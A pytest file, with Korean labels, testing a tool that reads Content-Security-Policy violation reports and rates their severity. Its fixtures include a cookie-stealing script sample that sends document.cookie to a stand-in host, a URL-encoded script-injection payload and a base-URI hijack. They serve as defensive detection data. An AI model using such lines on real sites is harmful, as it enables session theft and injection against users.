"""CSP 위반 신고 묶기와 나누기."""

import json

import pytest

from lab.any_tool import tool_for_file, tool_for_text
from lab.case_study75 import REPORTS
from lab.csp_log import look_csp, read_log, row, sample_csp_log

SITE = "https://shop.example"


def only(*rows):
    looked = look_csp("\n".join([row(f"{SITE}/", "img-src", "https://img.shop.example/a.png")] + list(rows)))
    return {(f.title, f.severity) for f in looked.findings if f.title != "정책이 우리 주소를 빠뜨림"}


@pytest.mark.parametrize("line, title, severity", [
    (row(f"{SITE}/", "script-src-elem", "chrome-extension"), "확장 프로그램이 만든 신고", "낮음"),
    (row(f"{SITE}/", "script-src-elem", "inline", source="moz-extension://a/b.js"), "확장 프로그램이 만든 신고", "낮음"),
    (row(f"{SITE}/s?q=%3Cimg%20onerror%3Dx%3E", "script-src-attr", "inline"), "주소에 넣은 스크립트가 페이지에 나옴", "높음"),
    (row(f"{SITE}/login", "script-src-elem", "inline", sample="new Image().src='//x.test/'+document.cookie"), "끼어든 스크립트로 보임", "높음"),
    (row(f"{SITE}/", "script-src-elem", "inline", sample="window.app = {}"), "페이지 안에 적은 코드가 걸림", "낮음"),
    (row(f"{SITE}/", "script-src", "eval"), "글을 코드나 HTML로 바꾸는 줄", "낮음"),
    (row(f"{SITE}/", "style-src-attr", "inline"), "페이지 안에 적은 꾸밈새가 걸림", "낮음"),
    (row(f"{SITE}/", "base-uri", "https://evil.test/"), "페이지의 기준 주소를 바꾸려 함", "높음"),
    (row(f"{SITE}/", "script-src-elem", "https://shop-assets.test/a.js"), "우리 이름과 비슷한 다른 도메인", "높음"),
    (row(f"{SITE}/", "script-src-elem", "https://www.googletagmanager.com/gtm.js"), "널리 쓰는 바깥 서비스", "낮음"),
    (row(f"{SITE}/", "script-src-elem", "https://a.stat-box.test/a.js"), "모르는 곳의 스크립트", "중간"),
    (row(f"{SITE}/checkout", "script-src-elem", "https://a.stat-box.test/a.js"), "모르는 곳의 스크립트 (중요한 화면)", "높음"),
    (row(f"{SITE}/", "form-action", "https://a.stat-box.test/a"), "모르는 곳으로 보내려 함", "중간"),
    (row(f"{SITE}/", "script-src", "data"), "data: 주소가 걸림", "중간"),
    (row(f"{SITE}/", "frame-ancestors", "https://a.test/"), "다른 사이트가 우리 페이지를 끼워 넣으려 함", "낮음"),
])
def test_judging(line, title, severity):
    assert only(line) == {(title, severity)}


def test_foreign_page_is_set_aside():
    rows = [row(f"{SITE}/{n}", "img-src", "https://img.shop.example/a.png") for n in range(3)]
    looked = look_csp("\n".join([*rows, row("https://copy.test/", "script-src", "inline")]))
    assert "우리 페이지가 아닌 곳의 신고" in {f.title for f in looked.findings}


def test_two_shapes_and_prefixes():
    # 크로미엄의 ReportingObserver가 준 모양
    new = {"type": "csp-violation", "url": f"{SITE}/b", "body": {"sourceFile": None, "lineNumber": None, "documentURL": f"{SITE}/b?x=1", "referrer": "", "blockedURL": "inline", "effectiveDirective": "script-src-attr", "originalPolicy": "script-src 'self'", "sample": "a()", "disposition": "report", "statusCode": 200}}
    old = {"csp-report": {"document-uri": f"{SITE}/a", "violated-directive": "script-src-elem 'self'", "blocked-uri": "https://x.test/a.js"}}
    text = "\n".join(["2028-08-14 INFO " + json.dumps(old), json.dumps([new, new]), "[info] " + json.dumps(old), "쓸모없는 줄", "{", ""])
    reports, skipped = read_log(text)
    assert [(r.kind, r.where) for r in reports] == [("script-src", "x.test"), ("script-src", "inline"), ("script-src", "inline"), ("script-src", "x.test")] and skipped == 2
    assert reports[1].only and reports[1].attr
    assert len(read_log(json.dumps([new, old], indent=2))[0]) == 2


def test_report_only_says_it_ran():
    looked = look_csp(row(f"{SITE}/checkout", "script-src-elem", "https://a.stat-box.test/a.js", only=True))
    assert "실제로 실행" in looked.findings[0].why and any("알리기만" in n for n in looked.notes)


def test_what_to_add():
    looked = look_csp(sample_csp_log())
    assert looked.add == [("img-src", "https://img.shop.example")] and "shop-example-cdn.test" in looked.never


def test_case_and_routing():
    looked = look_csp(REPORTS)
    top = looked.findings[0]
    assert top.severity == "높음" and "한 사람에게서만" in top.why and "24번" in top.evidence[0]
    assert tool_for_text(REPORTS) == "csp_log" == tool_for_file("reports.jsonl", REPORTS.encode()) == tool_for_file("a.log", REPORTS.encode())


def test_odd_values():
    for value in (None, 5, [], {}, "", "http://[", "https://" + "a" * 5000):
        for key in ("document-uri", "blocked-uri", "effective-directive", "original-policy", "script-sample"):
            node = {"csp-report": {"document-uri": f"{SITE}/", "effective-directive": "script-src", "blocked-uri": "inline", key: value}}
            assert look_csp(json.dumps(node)).findings
